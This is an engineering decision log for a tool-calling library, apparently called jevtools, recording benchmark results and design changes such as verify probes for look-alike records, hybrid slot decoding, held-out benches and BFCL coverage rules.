- Remaining ceiling miss, kept on purpose: inbox-17 "Email the head of legal…". The role is only in the contact's
  `notes`, which is not a `match` field, so `send_email` is not speculated (P6). An app would add a `role` field to
  `match`; the case shows that the ceiling depends on how the app describes its data.

## First live run: ref nouns name the entity

- Live evidence (2026-09-25, OpenRouter Decisions, `~typesafe/jev-latest`, one run per case; the first numbers from
  live Jev, and noisy: n = 99, no replays). `jevtools bench app` scored 72% correct against a 99% ceiling. In inbox,
  most misses were `send_email.to` electing `NOT_STATED` even with the right contact ranked first, e.g. "Email Tom
  that…" with Thomas Becker (alias Tom) as the only candidate gave `NOT_STATED` 0.92, and `to.present` 0.11.
- Cause: the slot noun came from the schema description, "The recipient's email address", so Jev was asked "Which
  option is the recipient's email address?" and "Does the user say or clearly imply the recipient's email address?".
  A user who names a person has not stated an address, and Jev answered that literally. With only the wording
  changed to "Which option is the recipient?", the right contact went from 0.07–0.33 to 0.47–0.85 on four cases.
- §3.2 `noun` default for `ref` slots → `spec.infer.ref_noun` drops a key format from the inferred noun, so it names
  the entity whose rows are the options: `X's email address|e-mail|id|identifier|key|path` → `the X`; `the
  [qualifier] <format> of Y` → `Y`; `the X <format>` → `the X`. A noun with nothing left (`the email address`) is
  unchanged, and `x-jev.noun` still wins. Other kinds are untouched: for a span, the format is what is extracted.
  The spec's `noun` row and the §13 R2 request were updated with it (5,888 → 5,856 characters). Templates are
  unchanged, so this is not a spec version bump, but the bytes of every Ballot with such a slot change; the golden
  fixtures were regenerated with no outcome or rule changed.
- The open question keeps the format (`prompts._typed_noun`): when nothing matched, the user types the value
  itself, so "What should the recipient's email address be?" stays. Menus use the entity noun ("Which recipient did
  you mean?").
- After: 80% correct (calls right 59% → 71%), 8 cases fixed and none broken, oracle ceiling unchanged (99%). The
  inbox cases it targeted now bind the right recipient, but several end as `P9.external.diffuse` clarifies: the
  composed Π is below the external tier's prior thresholds, which are uncalibrated until `tune`.

## Bench replays and negative controls

- `jevtools bench app --replays N` decides each case N times (the ceiling once); the table pools the records, so
  `n` counts records, and `AppReport.replays()` adds per-replay accuracy and the cases that flip.
- `--controls` runs §11.2 E2's gold-removed variants as decisions, not only as sentinel mass: `gold_removed` treats
  every scalar gold argument as removable and `without_rows` only strips `Registry` rows, so a date, an enum member,
  a path in a `FileIndex` or an ID the user typed stays reachable. A variant counts as a control only when the oracle
  cannot show the gold call on it (66 of 76 on the bundled domains). A shown call (execute or confirm) on a control is
  a false binding.
- First live result (3 replays): 6 false bindings in 198, all confirm cards on two look-alike substitutions (a record
  sharing a word with the request: "budget review" → "ACME quarterly review", "ACME renewal" → "ACME expansion").
  This is the "confident wrong election among distractors" of §14, measured. It also argues against conditioning
  the ref Choice on `present` to lift sentinel mass: the user did identify a record in these controls.

## LLM comparison and replayable recordings (2026-12-10)

- The app bench had no comparison: its live numbers stood alone → `jevtools bench app --llm MODEL`
  (`jevtools.bench.app.llm`) decides the same cases and the same negative controls with an LLM tool caller, scored
  by the same rules (`Gold.call_matches`, `Gold.allows`). The LLM gets what the jevtools run gets: the case's tools
  (without `x-jev` annotations) and conversation, and a system prompt with the user's profile, the context's time and
  every row of every registry and every path of every file index, all fields, with the key field named; a control's
  prompt lacks the gold rows, as `gold_removed_factory` builds its Router. It does not get jevtools' candidate pools,
  match notes or policy.
- Outcomes: one request per case, `parallel_tool_calls = false`. A tool call is `execute` (an LLM agent runs the
  calls it makes; a host that confirms every LLM call first is not what is measured); an `ask_user` call, a tool the
  run adds and the prompt says to use when several records fit or information is missing, is `clarify`; a text reply
  is `abstain`; a call to a tool the catalog lacks, or whose arguments are not a JSON object, is an `error` (nothing
  runs). So a label that allows only `confirm` (10 held-out writes) counts an LLM's call as a wrong execution even
  when it is the gold call; the report also gives the gold call made, whatever the outcome. A clarify question is
  free text, so `clarify useful` (does the menu offer the gold value) is not scored for an LLM. A request that fails
  after 3 retries is a backend failure, excluded from the control safety rate as in a Jev run.
- Every response is recorded (`--record DIR`: `replay_<i>.jsonl`, keyed by the SHA-256 of the canonical request)
  and replays offline (`--replay DIR`), so a reviewer can rescore a run without a key; the request is rebuilt from the
  case files and must hash to a recorded key. `--replay DIR` also re-decides a recorded `bfcl`, `when2call` or `tau2`
  run (`DIR/replay_0.jsonl`); before, only `app` replayed, though every bench recorded.
- A replay did not reproduce every decision (measured on the 2026-12-10 recordings: one of 1,431 merged-catalog
  decisions, five of 1,431 gpt-4.1-mini decisions). A run can send the same request twice (a case and a control that
  sends the case's request), each live call got its own answer, both were recorded, and a loaded cassette keeps one
  line per key, the last → `Cassette(..., sequence=True)` answers a repeated key with its lines in file order, then
  with its last line, and every bench `--replay` uses it. The default stays "a later line wins", so a re-recorded
  cassette (appended to) still serves its newer answers (§8.7). Since a sequence replay needs a file that holds one
  run, every bench `--record` refuses a cassette that already has lines instead of appending to it. LLM recordings
  are served by request key and case id (the LLM run decides with 8 workers, so file order is not decision order),
  falling back to the key alone.
- The repeated requests came from controls that removed nothing: E2 lists a case's scalar gold values as the rows to
  remove, and when those are a deal stage, an amount or a currency, no registry has such a row (h-crm-029 to 033 in
  the held-out set, crm-03 and crm-06 in the development set) → `control_cases` drops a variant whose removal takes
  no row out of the case's registries; held-out controls 193 → 188, development 66 → 64. `gold_removed` itself is
  unchanged, since `jevtools eval` E2 reports its own variants.
- The comparison's "gold call made, whatever the outcome" is printed by `--llm` runs: of the decisions whose label
  allows a call, the share whose outcome showed the gold call.

## Look-alike check (`verify`)

- Problem (measured): with the requested record missing, live Jev bound a record sharing one word with the request,
  in every replay: "Cancel the budget review" → *ACME quarterly review*, "Move the ACME renewal…" → *ACME expansion*,
  both confirm cards at C ≈ 0.6 (6 false bindings in 198 negative controls). The registry reports such a match as
  `exact` (the shared token), so code-side match quality cannot tell it from a true match, and the `rev` probe only
  guards against option order.
- Question wording, measured before building (85 true records vs 461 wrong ones from the controls): a Noul showing
  only the label ("Is X the event `request` refers to?") said yes (≥ 0.5) to 72% of true records and 0% of wrong
  ones, but the two groups overlapped at 0.4–0.5, where the look-alikes were. Showing the record's label **and its
  match note** (`T_VERIFY`, the candidate object form of the accept Nouls) said yes to 99% of true records and 2% of
  wrong ones; the two look-alikes scored 0.45 and 0.16.
- §3.5.3 new family `verify` (`T.P.verify.i`, a Noul), §3.8.3 new P9 band `unverified`: a call about to be shown
  (execute or confirm; not a user's click) whose elected record, in a top-level identity REF slot of a tier in
  `probes.verify` (write, external, critical by default), gets a verify answer below `shapes.verify_min` = 0.50
  becomes `clarify(menu)` on that slot, reason `verify`. A gate, not a factor: C is unchanged, so calibration and
  tuning are unaffected.
- One call per turn is kept: the first round asks verify on the `pools.verify_k` = 3 best-anchored records (match
  score, then pool order), which covers collisions ("Anna" → three contacts) and a registry shared by two slots
  (from/to accounts). Only when Jev elects a record outside those does the router ask one same-state follow-up round,
  through the resolver's optional `Verifiable.verify` hook (the router never calls `RefResolver` directly), with a
  fresh index so a qid is never reused within a decision. A key the user typed (an identifier anchor: `INC-1052`,
  `ticket 1100`) and a slot the user bound by a click get no verify. Nested slots (list items, record leaves) are not
  covered: the gate reads top-level slots only.
- The decode keeps a verify answer only while its candidate is the slot's elected value (`ToolDecode.verify`, gate
  `verify.<slot>`); a stale one after a re-election is dropped.
- Templates are additive (no existing wording changed), so the protocol stays `jevtools/0.1`, but every Ballot of a
  write/external/critical tool with an identity REF slot gains questions: the §13.4 R2 request goes from 13 questions
  and 5,856 characters to 16 and 7,460, and R3 from 15 to 21. Golden fixtures were regenerated with no outcome, rule
  or round count changed; the demo scripts answer `*.verify.*` with 0.94–0.96.
- The oracle answers verify from the candidate it was sent (by label, against the slot question's options), since a
  follow-up reuses the slot's qid prefix for another record.
- Live, 3 replays + controls (2026-09-25): false bindings 6 → **0** of 198; correct 82% → 81% (79/82/83 per replay,
  within run-to-run noise); the gate fired on no true case; 1 decision in 297 needed the follow-up round; input
  tokens per decision 2,817 → 3,315 (+18%).
- §3.8.3 `shapes.verify_min` 0.50 → **0.60** (2026-12-18). With reads in `probes.verify`, every control false binding
  of the 0.5.0 run was a read whose verify answer cleared 0.50: "my Savings account" → *Travel savings* at 0.52–0.74.
  The threshold only reads answers, so the 0.5.0 recordings were re-decided under 0.50–0.80 with no API call
  (docs/BENCH.md "Look-alike threshold"). At 0.60, control false bindings fell 8 → 5 (held-out) and 12 → 4 (all 31
  tools), and 3 of 1,637 right decisions became menus (h-hd-020 in one replay of each run, h-rs-009 in one);
  p2a is unchanged. The voice chess recording moves the other way: 4 right moves become questions, 1 wrong guess
  becomes right.
  Higher values cost more than they save (0.75: 0 and 2 false bindings, 22 right decisions lost in all). The R4 demo script
  now answers `read_file.path.verify.*` (0.9): it had none, and the scripted backend's neutral 0.5 failed the new
  threshold; golden fixtures changed only in ids, hashes and those answers. `Policy().sha256` is now
  `sha256:a71a5da0…`.
- §8.6 LexicalSimulator `verify` row (2026-12-18): the simulator had no rule for `verify` Nouls and answered the
  neutral 0.5, which passed at `verify_min` 0.50 and fails at 0.60 → `verify.<i>` is scored like `present`: 0.9
  when the candidate's label and match note score ≥ 0.5 as a real option, else 0.2.

## Record hints (experimental, off by default)

- Problem (measured): "Open the Q3 board deck" executed the read-only `search_files` in every replay (ws-01, ws-06,
  ws-07), although the same request's `read_file.path` Choice put 1.00 on the right file. The `tool` Choice sees only
  tool descriptions, so a request that describes a file instead of naming its path reads like a search.
- Tried on the tool question alone (5 open-a-file and 5 search requests): a sharper search description moved 1 of 3;
  "files in the workspace match the request" moved none; naming code's best-anchored file moved 9 of 10 to the right
  tool, but code's top record is sometimes the wrong one (the Q1 deck for "the Q3 deck"); naming the top 3 kept 9 of
  10 and put the open-a-file requests at 0.92–1.00, but turned "Is there a doc about the pricing change?" into
  opening one.
- `tool.record_hints` = k (default 0): the `tool` option of every considered tool gets `T_TOOL_MATCHES` for each
  top-level identity REF slot whose pool the user's words anchored, naming its k best-anchored records. Off by
  default, so Ballots are byte-identical without it; `jevtools bench app --policy` runs it. Five search cases whose
  words also anchor files (ws-16 … ws-20) were added to the workspace domain first, since the bench had one.
- Live, 104 cases × 3 replays + 198 controls, off vs k = 3: correct 82% → 83%, calls right 74% → 79%, wrong executions
  9 → 3, controls 0 false bindings either way. It fixes the open-a-file cases (ws-01/06/07 0/3 → 3/3) and costs the
  search cases with file words (100% → 67%, as tool menus or a search executed after all; none opened a file) and one
  negation (bank-15 "Don't pay the gym…" → a tool menu instead of abstain).
- It also exposed a masked miss: "Open the board deck" (three decks, gold: clarify) was right with hints off only
  because the tool Choice was unsure (`P5.tool.ambiguous`); the path Choice already elected the newest deck. With the
  tool certain, it executes the Q3 deck (read tier, no `verify`), and "Share the board deck…" confirms it. That is an
  identity slot reading "the X" as the most recent X; it needs its own fix before hints can be the default.

## Several fitting records (`unique`; `same_name`)

- Problem (measured): "Open the board deck" with three decks elected the newest (Q3, 0.80) although all three had the
  same match note; Jev reads "the X" as the current X. With hints off it still ended in a menu, but only because the
  tool Choice was unsure; `verify` cannot catch it (the Q3 deck *is* a board deck). A code rule ("the anchors tie")
  would be wrong: in R2 the history singles out Anna Keller, and "my savings" names the account called Savings.
- Wording, measured on every bench slot with a known answer (8 whose gold accepts several records and wants a menu,
  69 whose gold names one): "Could `request` refer to more than one of the options?" flagged 8/8 but 15/69 false
  alarms; "does `request` (with `history`) single out exactly one?" flagged 7/8 with 4/69 (two of them defensible:
  "the household survey" has two waves, "savings" two accounts; one real, "Cancel the budget review" at 0.18).
- §3.5.3 family `unique` (`T.P.unique`, a Noul whose `options` field lists up to `pools.unique_k` = 10 options,
  best-anchored first), asked in the first round for top-level identity REF slots with ≥ 2 real candidates in tiers
  `probes.unique` (default: none). §3.8.3: below `shapes.unique_min` = 0.50, a shown call becomes `clarify(menu)`
  (`P9.<tier>.ambiguous`, reason `unique`), checked before `verify`; a click wins. Split units treat it like `verify`.
- The oracle answers no only when the gold accepts several values *and* wants a menu (ws-05 accepts two destination
  folders because either is fine).
- Live, 104 cases × 3 replays + 198 controls, all four tiers: correct 82% → 83%, calls right 74% → 77%, search cases
  unchanged (100%), the deck cases become menus for the right reason; input tokens per decision +22% (3,461 → 4,206).
  With `tool.record_hints = 3` as well: 83%, calls right 77%, wrong executions 9 → 0, search cases 53%.
- Since 2026-12-24 the default is external and critical (DECISIONS "Look-alike pairs"): on reads and writes it also
  says no where a request names one of two similar records exactly.
- The `unique` run had one false binding in 198 controls: the original look-alike (inbox-09, budget review removed)
  passed `verify` in one of three replays. `verify` is not airtight under a changed request (0/198 when measured,
  1/198 here).
- §3.8.3 records named alike but for a number (2026-12-28) → **`shapes.same_name`, on for reads and writes.** The
  wrong executions left by the 2026-12-24 defaults are reads of the newest of several records the request does not
  tell apart, which `unique` (off on those tiers, see above) and `verify` (the newest *is* a weekly report) leave
  through. The check is computed in code: a shown call becomes a menu when another anchored record of the pool has
  the elected one's name apart from its numbers and the request tells them apart neither by a number nor by its words
  in the other match fields. A file's name is its file name without the extension; a registry row's is the first
  match field of its label template, past a key that holds a digit (`{id} {name}` → name; a variable keyed by its
  name, `income`, is that name). Words are split into letter and digit runs ("wave 2" says `wave2`, `09` is 9).
- It is narrower than the "anchors tie" rule rejected above on purpose: Anna Keller and Anna Rossi, or Savings and
  Travel savings, have different names, so it leaves them to Jev. A broader rule (another record holding every
  request word the elected one holds) was tried first on the same recordings and caught all 6 wrong executions and a
  wrong ACME confirm card, but it moved the oracle ceiling of the development cases from 99% to 97%: "the ticket
  about the VPN dropping" fits *VPN drops every hour* and *VPN client won't install* alike to a word check, and Jev
  had read the paraphrase. Users paraphrase, the held-out cases mostly do not, so it was not adopted.
- Measured by re-deciding recordings, no live run (BENCH "Records named alike but for a number"): 3 wrong executions
  fewer on each 2026-12-23 held-out recording ("Show me the weekly report"), none lost or gained elsewhere, and no
  right decision lost on any of 12 recordings or any oracle ceiling. "Open the budget" (`2025_budget_final`,
  `2026_budget_v3`) and "Move the ACME deal" (two deals with different names) still go through; their names differ
  by a word. The rule was revised twice on these recordings (spelled-out numbers, same-titled tickets of two
  requesters), so they are not an independent test of it.
- Not computed on a reply to a menu (round mode `resume`): the reply names the record by another route.

## Held-out bench and the defaults

- The development bench had shaped every feature since the first live run, so decisions between variants now use a
  generated held-out set (`bench/app/_heldout.py`, 284 cases over the same apps; `--heldout`). Its gold follows from
  the data and each description is checked against the rows when generated (two slips were caught that way: "the
  Alpha project notes" fits four files, and a `pay_bill` gold that named no account). The oracle solves every case.
- Live (BENCH "Held-out"): record hints +3 points and wrong executions 29 → 12, at a cost to search requests (100% →
  86%, as menus); `unique` +0 overall (+6 points on several fitting records, −20 on accounts, +22% tokens). Defaults:
  `tool.record_hints = 3`, `probes.unique = []`. The spec's §13.4/§13.5 requests now carry the send_email hint (R2
  7,629 characters, R5 6,162); golden fixtures were regenerated with no outcome, rule or round change.

## `verify` for reads; present sets NOT_STATED (measured, not adopted)

- Held-out, live, 3 replays, 582 control decisions each (BENCH "Held-out, round 2"): `probes.verify` with `read`
  took false bindings 12 → 7 (the Travel-savings/Savings balance look-alikes) at 82.6% → 82.2% correct (noise) and
  +5% tokens. Default: `verify` in all four tiers. The 7 left are "my Savings account" with Savings removed →
  *Travel savings*, which `verify` accepts: a travel savings account is a savings account.
- `probes.present_sets_not_stated` (off): the slot Choice's NOT_STATED mass replaced by 1 − P(present), the rest
  rescaled. Full-name emails went 0% → 20%, but correct fell 82.2% → 81.3%, payee payments 100% → 50%, and second
  rounds 15 → 39; asking `present` in the write tier as well was worse (80.3%). Traces show why: for "Send Lisa Wong
  a note…" the Choice gave NOT_STATED 0.55, Lisa Wong 0.24, NONE_OF_THESE 0.20; rescaled, NONE_OF_THESE still takes
  0.43 and triggers a widen round. The per-record `verify` Nouls of the same request said 0.86 for Lisa Wong and
  0.10–0.21 for the others: on exact names, independent per-record Nouls discriminate where the one Choice hedges.

## Slot question tree (`probes.slot_decider = "tree"`, measured, not adopted)

- Idea: decide an identity REF slot by a small tree of Nouls (does the user identify one? `present`; is it this
  record? `verify` per best-anchored record) instead of its Choice: P(i) = P(present) · w_i / (Σw + w_none), with
  w_i = v_i · Π_{j≠i}(1 − v_j) and w_none = Π(1 − v_j). The Choice still decides when it puts ≥ 0.5 on a record no
  verify Noul asked about. Asked with `present` in every tier.
- Held-out, live, 3 replays (BENCH "Slot question tree"): full-name emails 0% → 88%, several fitting records 93% →
  100%, wrong executions 11 → 0, false bindings 7 → 5; but correct 82.3% → 74.2%: described files 94% → 52%,
  events 74% → 30%, payee payments 100% → 17%. Misses moved to the policy stage (54 → 152).
- Why: where the Choice is sharp the tree is duller (Choice 0.99–1.00 vs verify 0.93–0.97, times `present`
  0.67–0.96), and the critical tier's L sums every factor's shortfall, so payments fall below confirm. Where the
  Choice hedges or errs the tree is right ("Push the Budget review…": Choice elects ACME quarterly review 0.53, verify
  prefers Budget review 0.65 vs 0.41). The two signals are complementary; the next step is a hybrid, compared
  offline on recorded answers (cassettes) before a live confirmation.

## Hybrid slot decoding (`probes.slot_decider = "hybrid_max"`, default)

- Cassettes made the comparison fair and cheap: `jevtools bench app --record DIR` stores every Jev answer (one
  cassette per replay), `--replay DIR` re-decides the same answers offline under another policy. On one held-out
  recording (852 decisions, same answers for every rule): `choice` 79.4%, `tree` 74.5%, `hybrid_max` 86.2%,
  `hybrid_safe` 79.2%.
- Two corrections before the default: on disagreement the first `hybrid_max` followed the tree even when its top was
  NOT_STATED (a lukewarm `present` in the read tier threw away correct, confident Choices: described files 94% →
  79%), and asking `present` in every tier cost files and research on its own. Now the tree overrides the Choice
  only when the verify Nouls single out one record (P > 0.5, the others < 0.5), which also keeps uninformative
  answers (all 0.5, or yes to every record, as scripted fixtures give) from overriding it; `present` stays in its
  default tiers, the tree using 1 − the Choice's NOT_STATED elsewhere.
- Live, held-out, 3 replays, 582 control decisions (BENCH "Hybrid slot decoding"): correct 82.4% → 90.0% (90 / 90 /
  90), calls right 78.7% → 88.6%, full-name emails 0% → 86%, inbox 52% → 87%, no category worse by more than one
  case, false bindings unchanged (8, the Savings/Travel savings read look-alikes), no extra questions or tokens. On
  that recording's answers, `choice` scores 83.0% and the final rule 90.0%.
- Bench fixes found on the way: a decision that failed at the backend (an outage window hit 141 of 582 control
  decisions in three parallel runs) counted as a safe control; the bench now retries it twice with backoff, reports
  `backend_failures`, and leaves them out of the control safety rate. And "Email Bob that…" was labelled as Robert
  Brown (alias Bob) although Bob Meier exists; the generator now checks aliases against names (a menu case).

## Search cues, typed-key verify, and the present fallback

- Held-out, live, 3 replays + 582 control decisions (BENCH "Search cues and typed keys"), against a fresh baseline
  (90.3%): skipping record hints when the request carries a search cue ("is there", "find", "which files"; per
  locale, `tool.hints_skip_search`) took search requests 86% → 100% and wrong executions 12 → 4; asking `verify`
  for typed keys too (`probes.verify_typed_keys`) moved typed-ID misses from P7 (not elected) to P9 (elected, C just
  under the read threshold); together 92.0%.
- The typed-ID confidence was held down by the tree's `present` estimate where `present` is not asked (1 − the
  Choice's NOT_STATED ≈ 0.6 on "Show me INC-1043"). It is now the larger of that and the strongest verify answer: a
  record Jev says the request clearly refers to is a record the user identified. Live with all three: 93.2% (94 /
  93 / 93), typed IDs 77% → 91%, helpdesk 77% → 87%, wrong executions 3 (read tier), 0 wrong shown calls in the
  write tier and above, false bindings 7 (unchanged). Replaying that run's answers with and without the fallback:
  93.5% vs 92.1%, typed IDs 91% vs 80%, every other category identical, false bindings identical.
- The 7 false bindings left are the Savings/Travel savings read controls: with "Savings" removed, "my Savings account"
  fits Travel savings, and Jev's verify accepts it. Kept as a defensible reading, not tuned away; these controls are
  ambiguous by construction (the removed record's name is part of another's).

## Remaining misses, one by one

- Wrong executions: all three were one held-out case, "Show me the Alpha project notes", labelled ambiguous because
  its words also fit three `meeting_notes_*.md` files; Jev opened `projects/alpha/notes.txt`, the file named that.
  The generator now treats a description as unique when exactly one fitting file's own name adds no word to it
  (`named_exactly`); no other case changes. A label fix, noted as such: the wrong-execution count falls because of it.
- Typed tickets under the threshold: the ones left are all "Open ticket INC-…", where Jev splits between the ticket
  and NONE_OF_THESE and doubts the tool. In helpdesk language "open a ticket" usually means creating one; asking is
  a defensible answer. Not tuned.
- "Freeze the card ending in 4421" → tool menu: a bug. A bare number anchored a record only after a cue word, so
  "ending in 4421" matched nothing, and the only anchor was the word "card" in "Debit card ending in 7702": the hint
  and the verify Noul named the wrong card and Jev read the request as unsupported. "ending in / ends in / ending
  with / digits" (and de/fr forms) are now number cues, and a typed key ranks first among anchored records in hints
  and verify (`candidates.anchor_rank`). Live: card requests 100% in both runs since.
- Live after all three (held-out, 3 replays): 93.2% (93 / 93 / 93), 1 wrong execution ("Open the budget": the newer
  of two budgets), 0 wrong calls shown in the write tier and above, false bindings 8 (the Savings controls).

## A 31-tool catalog, and why there is no tool tree (yet)

- `jevtools bench app --merged-catalog` gives every case the tools of all six apps (31, names distinct) with its own
  context and data. Live, held-out, 3 replays (BENCH "A 31-tool catalog"): correct 93.2% → 91.2%, the tool
  question's top wrong in 21 of 852 decisions (6 with one app), input tokens per decision 4,573 → 9,807, one
  decision lost to a service outage (retried, then counted as a miss).
- Most wrong picks are near-duplicate tools from two apps that a real catalog would not carry side by side:
  `share_file` → `share_report` (6; the one wrong call shown in the write tier is this: the right file shared with the
  right person by the other app's tool) and `summarize_dataset` → `read_file` (3). Genuine confusions: `search_files`
  → `list_events` (5, "Look for anything on the kickoff"); the rest are cautious (NO_TOOL ↔ UNSUPPORTED).
- The large-catalog cost is tokens: tools of other apps become viable with the case's own data (`send_email` finds
  recipients in the workspace's people), so a request carries 46 questions instead of 17. A tool tree could prune
  them only by asking in stages (the tool first, the chosen branch's slots next), a second Jev round per turn, to
  save about $0.0002 per decision. Not built: it would fix a handful of genuine confusions and trade latency for a
  cost that is already small. The bench can measure it if catalogs of 100+ tools or token budgets make it worth it.

## BFCL live

- First live run of the external benchmark (BENCH "BFCL live"): all 3,051 default cases, $0.23. It confirms the
  README's positioning: 24–31% strict on the call categories (the 35–42% coverage ceiling), 71–93% within the
  ceiling, 97–98% strict on irrelevance.
- The BFCL runner now treats a decision that failed closed at the backend (P0) as a `BackendFailure` error after two
  retries with backoff. Before, an outage produced an abstain, which BFCL's checker scores as correct on the
  irrelevance categories. `--record DIR` keeps the run's answers for offline re-scoring.

## BFCL coverage: places, proper nouns, unit amounts (2026-12-18)

- §4.2.6: a place mention claims its proper-noun run, so a generic string slot (`start_location`, `origin`) never saw
  "Sydney" in "directions from Sydney" → the generic role default also takes `place`, offered as written.
- §4.2.6: a `place` slot took gazetteer places only, so "in California" or "near Brooklyn" offered nothing → an
  undeclared place slot (no `canon`) also takes proper-noun runs, from the user's own words only, and only when the
  gazetteer found no place there. Unconditionally, a sentence's first word came too ("Weather in Zurich" offered
  "Weather", which the simulator elected); from observations, the weather question of golden R6 step 2 became a
  ballot of invoice words. A slot with `canon` keeps gazetteer places only (a proper noun has no canonical value).
- §4.2.4: a unitless quantity slot with no bare number in the request offered nothing for "over the next 20 years"
  or "$100" → it takes the amounts of stated quantities and sums. A bare number still wins, and a slot with a
  dimension keeps its own filtering. `_years`, `_months`, `_weeks` (and the bare words) now infer time units.
- Tried and reverted: offering a temporal string slot its mention as written (+4 BFCL cases).
- Effect: the BFCL oracle ceiling 61.9% → 64.1% (the four call categories 38.1–43.0% → 39.0–51.0%; tools not asked
  about 256 → 82). The app-bench ceilings and every app-bench request are unchanged (the recordings of 2026-12-10
  replay with no miss), and so are the golden fixtures. Live (BENCH "BFCL coverage"), the cases whose ballots changed
  gained 66 strict passes over 1,911 call cases.

## BFCL coverage: regions and whole names (2026-12-19)

- Diagnosis: 314 BFCL call cases missed exactly one value, a string that stands in the user's text. The misses follow a
  few patterns, so each got a rule, measured on its own (oracle ceiling over the 1,911 call cases, 818 before; real
  options per span slot, 5.34 before): `City, Region` as written +84 at 5.50; a name without `'s` +13 at 5.37; names
  joined by particles +10 at 5.35; noun phrases without their determiner +13 at 6.45; the pieces of a phrase between
  its prepositions +35 at 7.78; single content words +45 to +52 at 7.29–8.62; IPv4 addresses +1. All together: 1,032 at
  12.04.
- §4.2.6 → the first three are in (mention kinds `region` and `part`): 923 at 5.51. `region` goes to generic and
  place slots, not to a slot with `canon` (its value is the gazetteer's, not the user's spelling); `part` to generic
  slots. They come from the user's words only, copy a contiguous run of them, and take the lowest claiming rank, so a
  more specific reading still claims them.
- What counts as a region: a country, a US state or Canadian province (`data/states.json`, names only), or a code of
  two or three capitals. Any capitalized word would also have joined "Paris, London" and "Anna, Bob". Cost: 3 cases
  ("Chennai, Tamil Nadu").
- An article joins a name only after a particle ("Bank of the West"). Alone it made "Mark the Globex" a name, because a
  sentence's first word reads as a proper noun: 46 of 1,152 app-bench ballots had changed, and 2 do now ("Canton of
  Zurich", right, in h-bank-023 with all 31 tools and in its control), for tools the first round does not ask about: the three app
  recordings of 2026-12-10 replay with no miss and the same results.
- The other rules stay out. Run live as one set (BENCH), they added 46 strict passes to the 86 of the cheap set, for 21%
  more input tokens and 18 fewer passes on cases that were reachable before, and 285 of 1,517 app-bench requests changed.
  jevtools is meant for the app setting, where every generic slot would carry the extra distractors.

## Look-alikes left at `verify_min` 0.60 (2026-12-19)

The 9 control false bindings (5 held-out, 4 with all 31 tools) and 3 wrong executions left in the re-decided 0.5.0
recordings are three different things:

- *Savings* → *Travel savings* (8 of 9, h-bank-001 and h-bank-002, reads, verify 0.60–0.77). Tried on the recordings:
  - "the record's name has words the request lacks" does not separate them: 374 of 709 right bindings are like that too
    ("my Mastercard" → *Mastercard ending in 1180*);
  - a threshold of 0.75 for the read tier alone would stop 7 of the 8 and lose 2 of 516 right reads. **Not adopted:** all 8
    come from one pair of accounts, so the bench cannot tell a better threshold from a fitted one, and it would make
    reads stricter than writes. It needs more look-alike pairs first. An app that wants it today can set
    `shapes.verify_min` for all tiers.
- h-crm-028 (1 of 9) is not a look-alike. With all 31 tools and deal D-1139 removed, `get_ticket` took "D-1139" as its
  `ticket_id`. A CRM case's context registers no ticket source, so that slot is a plain string, with no record to verify.
  An app that registers its tickets gets an empty pool there. No change.
- h-ws-017 (the 3 wrong executions) is a tool choice: `share_report` and `share_file` both fit "share the weekly report
  with Priya Nair", with the same file and person bound at verify 0.92–0.98. Nothing in the request tells them apart; the
  app's tool descriptions have to. No change.

## Look-alike pairs (2026-12-23)

- Bench gap → `jevtools bench app --lookalike` (`_lookalike.py`): 18 pairs of records over the six apps, one name
  holding the other's (*Checking* and *Business checking*, *Design sync* and *Design sync prep*), 58 requests naming one
  of the two, each with its control. The look-alike false bindings had all come from one pair of accounts, so a
  threshold set on them could not be told from one fitted to them. The pairs' records live in copies of their
  registries under `lookalike/`; the other benches never see them. A tool that takes two records (a transfer, a bill)
  scores only the look-alike's slot and marks the other `ignore`, so the control removes the look-alike alone; the
  oracle answers an `ignore` argument with its value (it had answered "any").
- Rule, set before the live run: re-decide the recording at `verify_min` 0.60 and 0.75. A read-tier 0.75 is adopted
  only if, on the pairs, it stops at least half of the read-tier control false bindings and turns at most 2% of the
  right read decisions (pairs and held-out recordings together) into menus. If 0.75 passes the same test on every
  tier, the one threshold is raised instead, so reads do not become stricter than writes. Otherwise 0.60 stays.
- Result (BENCH "Look-alike pairs", live 2026-12-23) → **0.60 stays.** With the named record removed, the partner was
  bound in 92 of 174 controls (81 executed): 44 of 66 reads, 35 of 48 writes (32 executed), 8 of 42 external and 5 of
  18 critical calls (confirm cards). 0.75 stopped 7 of the 44 reads (37 left), not half, and 6 of the 35 writes;
  it turned no right decision of the pairs into a menu, and 2 of 329 right held-out reads. The verify Noul answers
  above 0.75 for most of these records, so no threshold separates them.
- What is left open: the two kinds of control are not alike. A request that names the longer record ("the Globex
  pilot extension deal") bound the shorter one in 38 of 87 controls, and the user named something no record has. One
  that names the shorter record ("the Globex pilot deal") bound the longer one in 54 of 87, which is also what a user
  who shortens a name means ("the ACME renewal" for *ACME renewal 2027*). Neither is changed here.
- Stricter verify criteria (BENCH "Jev's answers moved", 2026-12-23) → **not adopted yet.** V1 ("a name in `request`
  with a word this one's name lacks names a different one") cut the partner calls of the look-alike pairs from 92 to
  37 of 174 and lost no right decision, but it shared the newest of several files twice more on the held-out cases;
  V2 (also "without a word of this one's name") rejected first names ("Sven" for Sven Keller). It waits on the
  several-files failure below.
- Jev's answers to the same questions moved between 2026-12-10 and 2026-12-23: held-out 828 → 807 right, wrong
  executions 0 → 6, all reads of the newest of several files ("Show me the weekly report": 0.39 → 0.87 on the newest).
  `probes.unique` on every tier stops 5 of the 6 and both shares V1 added, and costs 30 right decisions on the
  look-alike pairs, where it says a request that names one of two similar records exactly singles out neither → it
  stays off. Open: a guard for several fitting files that a request names alike, for the tiers that send.
- §3.8.3 verify criteria and `probes.unique` (2026-12-24) → **V1 is the default verify criterion
  (`probes.verify_criteria = "name_words"`), and `probes.unique` is on for external and critical calls.** The rule
  above left V1 waiting on the several-files failure on the tiers that send, so the two were tried together, live on
  2026-12-23 (BENCH "V1 with `unique` on the tiers that send", 3 replays): look-alike partner calls 92 → 33 of 174,
  held-out right 807 → 813, held-out control false bindings 6 → 1, wrong executions 6 → 6 (the same reads of the
  newest file, a tier this leaves alone). The cost is 9 of 174 right look-alike decisions, nearly all transfers and
  payments, that become menus where they had been confirm cards, and 7% more input tokens. No rule was set before
  this run; the decision rests on it alone.
- The verify wording is a policy setting, not a constant, so the recordings made before it changed replay: every
  bench recording of the releases and the chess recordings in `examples/fixtures` send the old questions, and
  `Policy.from_dict(RECORDED_BEFORE_2026_12_24)` (`probes.verify_criteria = "similar"`, `probes.unique = []`) sends
  them again (the 2026-12-10 held-out recording: 1,544 hits, no miss). Example 09 replays under it.
